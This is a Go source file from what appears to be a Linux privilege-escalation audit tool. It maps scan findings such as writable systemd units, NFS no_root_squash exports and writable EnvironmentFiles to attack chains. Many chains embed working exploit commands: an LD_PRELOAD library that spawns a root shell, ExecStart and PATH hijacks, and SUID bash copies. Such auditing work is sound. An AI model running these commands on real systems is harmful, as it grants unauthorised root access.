package core

import (
	"fmt"
	"path/filepath"
	"strings"

	"talaria/models"
)

// ── CHAIN 11: Writable systemd service files (#3) ──────────────
type WritableServiceChain struct{}

func (c *WritableServiceChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, w := range report.Writeable {
		if strings.Contains(w.Type, "Writable Systemd Service") || strings.Contains(w.Type, "Systemd Generator Writable") {
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("Writable systemd unit: %s", w.Path),
				RiskLevel:   "100% CONFIRMED",
				Description: "Modify ExecStart to execute a malicious command as root on next service restart or system boot.",
				Exploit:     fmt.Sprintf("echo -e '[Service]\\nExecStart=/tmp/rootshell\\n' > %s && systemctl daemon-reload && systemctl restart <service>", w.Path),
				TargetPath:  w.Path,
			})
		}
	}
	return results
}

// ── CHAIN 14: NFS Exports no_root_squash ──────────────
type NfsNoRootSquashChain struct{}

func (c *NfsNoRootSquashChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, nfs := range report.NFSExports {
		if nfs.IsDangerous && nfs.HasNoRootSquash {
			desc := "Mount the share from a remote client as root, upload a SUID root shell (e.g. /bin/bash with chmod u+s), and execute it locally."
			if nfs.IsWritable {
				desc += " The NFS export directory is also directly writable by the current local user."
			}
			results = append(results, ChainResult{
				Name:        fmt.Sprintf("NFS Export '%s' has no_root_squash", nfs.Path),
				RiskLevel:   "100% CONFIRMED",
				Description: desc,
				Exploit:     fmt.Sprintf("Mount %s remotely -> cp /bin/bash ./shell && chmod +s ./shell -> run locally", nfs.Path),
				TargetPath:  nfs.Path,
			})
		}
	}
	return results
}

// ── CHAIN 15: Dangerous Polkit Rules ──────────────
type PolkitDangerousRulesChain struct{}

func (c *PolkitDangerousRulesChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, pk := range report.PolkitRules {
		if !pk.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Polkit JS rule in '%s' grants passwordless authorization", pk.FilePath),
			RiskLevel:   "100% CONFIRMED",
			Description: fmt.Sprintf("Allows any user or vulnerable group to run action '%s' without credentials.", pk.Action),
			Exploit:     fmt.Sprintf("Trigger the action via pkexec or dbus interface: %s", pk.Action),
			TargetPath:  pk.FilePath,
		})
	}
	return results
}

// ── CHAIN 18: Systemd EnvironmentFile → Root Code Execution (E2) ──────────────
// Cross-references writable EnvironmentFile findings (from A6 scanner) to
// confirm a root code-execution chain via service restart.
type EnvFileRootChain struct{}

func (c *EnvFileRootChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, ef := range report.EnvFileResults {
		if !ef.IsWritable {
			continue
		}

		var exploit string
		switch ef.InjectionType {
		case "LD_PRELOAD":
			exploit = fmt.Sprintf(
				"# Compile a malicious shared library:\n"+
					"  echo 'void __attribute__((constructor)) init(){setuid(0);setgid(0);system(\"/bin/bash\");}' > /tmp/evil.c\n"+
					"  gcc -shared -fPIC -o /tmp/evil.so /tmp/evil.c\n"+
					"# Inject into env file and trigger restart:\n"+
					"  echo 'LD_PRELOAD=/tmp/evil.so' >> %s\n"+
					"  systemctl restart %s  # or wait for reboot",
				ef.EnvFilePath, ef.ServiceName,
			)
		case "PATH":
			exploit = fmt.Sprintf(
				"# Place a malicious binary shadowing a command the service calls:\n"+
					"  cp /bin/bash /tmp/evil && chmod +s /tmp/evil\n"+
					"# Prepend /tmp to PATH in the env file and trigger restart:\n"+
					"  sed -i 's|^PATH=|PATH=/tmp:|' %s\n"+
					"  systemctl restart %s  # or wait for reboot",
				ef.EnvFilePath, ef.ServiceName,
			)
		default:
			exploit = fmt.Sprintf(
				"# Inject LD_PRELOAD into the writable env file:\n"+
					"  echo 'LD_PRELOAD=/tmp/evil.so' >> %s\n"+
					"# Build evil.so: gcc -shared -fPIC -o /tmp/evil.so evil.c\n"+
					"  systemctl restart %s  # or wait for service restart / reboot",
				ef.EnvFilePath, ef.ServiceName,
			)
		}

		riskLevel := "100% CONFIRMED"
		if ef.RiskLevel == "HIGH" {
			riskLevel = "POTENTIAL"
		}

		results = append(results, ChainResult{
			Name: fmt.Sprintf(
				"Writable EnvironmentFile '%s' (service: %s) → %s injection → root on restart",
				ef.EnvFilePath, ef.ServiceName, ef.InjectionType,
			),
			RiskLevel: riskLevel,
			Description: fmt.Sprintf(
				"Service '%s' (unit: %s) loads environment from '%s' which is writable by the "+
					"current user. Injecting LD_PRELOAD or PATH causes arbitrary code to execute "+
					"as root the next time the service is restarted.",
				ef.ServiceName, ef.ServiceFile, ef.EnvFilePath,
			),
			Exploit:    exploit,
			TargetPath: ef.EnvFilePath,
		})
	}
	return results
}

// ── CHAIN 22: Unauthenticated Local Service Access ────────────────────────
type ServiceBlankAuthChain struct{}

func (c *ServiceBlankAuthChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, s := range report.Services {
		if !s.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Unauthenticated Service '%s' exposed on loopback", s.ServiceName),
			RiskLevel:   "100% CONFIRMED",
			Description: s.Reason,
			Exploit:     s.ExploitHint,
		})
	}
	return results
}

// ── CHAIN 23: D-Bus System Policy Bypass ──────────────────────────────────
type DBusPolicyRootChain struct{}

func (c *DBusPolicyRootChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, d := range report.DBusPolicy {
		if !d.IsDangerous {
			continue
		}
		exploit := d.ExploitHint
		if exploit == "" {
			exploit = fmt.Sprintf("dbus-send --system --dest=%s / --print-reply org.freedesktop.DBus.Introspectable.Introspect", d.ServiceName)
		}
		riskLabel := "LIKELY"
		if d.RiskLevel == "CRITICAL" {
			riskLabel = "100% CONFIRMED"
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("D-Bus Policy Exposure — '%s'", d.ServiceName),
			RiskLevel:   riskLabel,
			Description: d.Reason,
			Exploit:     exploit,
		})
	}
	return results
}

// ── CHAIN 25: Systemd Drop-in Override → Root Execution ──────────────────
type SystemdOverrideChain struct{}

func (c *SystemdOverrideChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, ov := range report.SystemdOverrides {
		if !ov.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Systemd override vulnerability in '%s' (service: %s)", ov.Path, ov.ServiceName),
			RiskLevel:   ov.RiskLevel,
			Description: fmt.Sprintf("%s. Allows persistence or privilege escalation to root on service restart / boot.", ov.Reason),
			Exploit:     ov.ExploitHint,
			TargetPath:  ov.Path,
		})
	}
	return results
}

// ── CHAIN 27: Udev Event Rule & Execution Target → Root ───────────────────
type UdevRootChain struct{}

func (c *UdevRootChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, u := range report.UdevResults {
		if !u.IsDangerous {
			continue
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Udev rule vulnerability in '%s' (%s)", u.RuleFile, u.Directive),
			RiskLevel:   u.RiskLevel,
			Description: fmt.Sprintf("%s. Allows stealthy root code execution on kernel device events.", u.Reason),
			Exploit:     u.ExploitHint,
			TargetPath:  u.Path,
		})
	}
	return results
}

// ── CHAIN 30: Package Manager Hook & Repo Hijack → Root ──────────────────
type PackageHookChain struct{}

func (c *PackageHookChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult

	// Check if automated package update timers or crons are running
	hasAutomatedUpdates := false
	var updateTrigger string

	for _, timer := range report.SystemdTimers {
		tLower := strings.ToLower(timer.Path)
		if strings.Contains(tLower, "apt-daily") || strings.Contains(tLower, "unattended-upgrades") ||
			strings.Contains(tLower, "dnf-makecache") || strings.Contains(tLower, "yum-cron") {
			hasAutomatedUpdates = true
			updateTrigger = fmt.Sprintf("Systemd timer/service '%s'", filepath.Base(timer.Path))
			break
		}
	}

	if !hasAutomatedUpdates {
		for _, cron := range report.CronJobs {
			cLower := strings.ToLower(cron.Command)
			if strings.Contains(cLower, "apt") || strings.Contains(cLower, "yum") || strings.Contains(cLower, "dnf") ||
				strings.Contains(cLower, "unattended-upgrade") {
				hasAutomatedUpdates = true
				updateTrigger = fmt.Sprintf("Cron job '%s'", cron.Command)
				break
			}
		}
	}

	for _, pkg := range report.Packages {
		if !pkg.IsDangerous {
			continue
		}

		riskLevel := "POTENTIAL"
		if pkg.IsHookDir && hasAutomatedUpdates {
			riskLevel = "100% CONFIRMED"
		} else if pkg.RiskLevel != "" {
			riskLevel = pkg.RiskLevel
		}

		desc := pkg.Reason
		if pkg.IsHookDir && hasAutomatedUpdates {
			desc = fmt.Sprintf("%s Automated execution is ACTIVE via %s.", pkg.Reason, updateTrigger)
		}

		targetPath := pkg.Path
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Package manager '%s' misconfiguration in '%s'", pkg.Name, pkg.Path),
			RiskLevel:   riskLevel,
			Description: desc,
			Exploit:     pkg.ExploitHint,
			TargetPath:  targetPath,
		})
	}

	return results
}

// ── CHAIN 41: Fstab User-Mount & Hardening ──────────────────
type FstabMountChain struct{}

func (c *FstabMountChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, fs := range report.Fstab {
		risk := "POTENTIAL"
		if fs.IsDangerous {
			risk = "POTENTIAL - SUID PAYLOAD DELIVERY"
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Insecure Mount Configuration: %s (%s)", fs.MountPoint, fs.FSType),
			RiskLevel:   risk,
			Description: fs.Reason,
			Exploit:     fs.ExploitHint,
			TargetPath:  fs.MountPoint,
			TriggerType: "⚡ INSTANT",
			MitreID:     "T1548",
		})
	}
	return results
}

// ── CHAIN 43: Git Hook Injection in Shared Repos ────────────
type GitHookRootChain struct{}

func (c *GitHookRootChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, gh := range report.GitHooks {
		risk := "100% CONFIRMED"
		if !gh.IsDangerous {
			risk = "POTENTIAL"
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Shared Git Hook Injection: %s (%s)", filepath.Base(gh.RepoPath), gh.HookName),
			RiskLevel:   risk,
			Description: gh.Reason,
			Exploit:     gh.ExploitHint,
			TargetPath:  gh.HookPath,
			TriggerType: "🔑 ON-LOGIN",
			MitreID:     "T1546",
		})
	}
	return results
}

// ── CHAIN 44: Xinetd Service Configuration Hijack ───────────
type XinetdRootChain struct{}

func (c *XinetdRootChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, x := range report.Xinetd {
		risk := "100% CONFIRMED"
		if !x.IsDangerous {
			risk = "POTENTIAL"
		}
		results = append(results, ChainResult{
			Name:        fmt.Sprintf("Xinetd Service Configuration Hijack: %s", x.ServiceName),
			RiskLevel:   risk,
			Description: x.Reason,
			Exploit:     x.ExploitHint,
			TargetPath:  x.ConfigFile,
			TriggerType: "⚡ INSTANT",
			MitreID:     "T1543.002",
		})
	}
	return results
}

// ── CHAIN 49: NFS No-Root-Squash Local Mount Correlation ────
type NfsLocalMountChain struct{}

func (c *NfsLocalMountChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, nfs := range report.NFSExports {
		if !nfs.HasNoRootSquash {
			continue
		}
		for _, fs := range report.Fstab {
			if strings.Contains(fs.FSType, "nfs") && (fs.Device == nfs.Path || strings.HasSuffix(fs.Device, nfs.Path)) {
				results = append(results, ChainResult{
					Name:        fmt.Sprintf("NFS no_root_squash Export Locally Mounted: %s -> %s", nfs.Path, fs.MountPoint),
					RiskLevel:   "100% CONFIRMED",
					Description: fmt.Sprintf("NFS export '%s' (no_root_squash) is mounted locally at '%s'. Remote mount is not required — unprivileged users can deploy SUID binaries via local mount if permissions permit.", nfs.Path, fs.MountPoint),
					Exploit:     fmt.Sprintf("cp /bin/bash %s/rootshell && chmod +s %s/rootshell", fs.MountPoint, fs.MountPoint),
					TargetPath:  fs.MountPoint,
					TriggerType: "⚡ INSTANT",
					MitreID:     "T1136.001",
				})
			}
		}
	}
	return results
}

// ── CHAIN 50: Insecure Shared Memory / Tempfs SUID Delivery ─
type ShmSuidDeliveryChain struct{}

func (c *ShmSuidDeliveryChain) Evaluate(report *models.ScanReport) []ChainResult {
	var results []ChainResult
	for _, m := range report.MountResults {
		if m.IsDangerous && m.MountPoint == "/dev/shm" && strings.Contains(m.MissingFlag, "nosuid") {
			results = append(results, ChainResult{
				Name:        "Insecure Shared Memory Partition Allows SUID Execution: /dev/shm",
				RiskLevel:   "POTENTIAL",
				Description: "The /dev/shm shared memory partition is mounted without 'nosuid' and is world-writable by default. Any SUID binary written or linked here will execute with elevated privileges.",
				Exploit:     "cp /tmp/suid_payload /dev/shm/payload && /dev/shm/payload",
				TargetPath:  m.MountPoint,
				TriggerType: "⚡ INSTANT",
				MitreID:     "T1548.001",
			})
		}
	}
	return results
}
